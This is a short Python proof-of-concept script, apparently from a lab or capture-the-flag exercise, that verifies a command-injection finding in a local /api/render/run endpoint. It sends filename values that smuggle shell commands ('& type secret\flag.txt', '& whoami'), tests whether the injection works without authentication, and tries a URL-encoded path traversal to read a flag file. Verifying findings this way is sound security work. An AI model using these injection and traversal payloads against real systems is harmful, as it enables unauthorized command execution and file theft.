# -*- coding: utf-8 -*-
"""#726 复核: /api/render/run 命令注入 (8890, L4)"""
import json, urllib.request

BASE = "http://127.0.0.1:8890"

def req(method, path, body=None, headers=None):
    data = json.dumps(body).encode() if body is not None else None
    h = {"Content-Type": "application/json"}
    if headers:
        h.update(headers)
    r = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

print("health:", req("GET", "/health"))
st, b = req("GET", "/")
print("root:", st, b[:300])

st, b = req("POST", "/api/login", {"username": "alice", "password": "alice123"})
print("login:", st)
tok = json.loads(b)["token"]
AUTH = {"Authorization": "Bearer " + tok}

# 基线: 正常文件名
print("\n[baseline]", req("POST", "/api/render/run", {"filename": "secret\\flag.txt"}, AUTH))
# 不存在的文件
print("[baseline-miss]", req("POST", "/api/render/run", {"filename": "nope.txt"}, AUTH))
# 注入 & 
p_inj = 'x" & type secret\\flag.txt & "'
print("[inject &]", req("POST", "/api/render/run", {"filename": p_inj}, AUTH))
# 注入: whoami 证明任意命令
print("[inject whoami]", req("POST", "/api/render/run", {"filename": 'x" & whoami & "'}, AUTH))
# 注入: 无 token 时是否也要鉴权
print("[inject no-auth]", req("POST", "/api/render/run", {"filename": p_inj}))
# 对照: /media 路径穿越 (L4 同档另一族)
print("\n[media trav]", req("GET", "/media/..%2fsecret%2fflag.txt"))
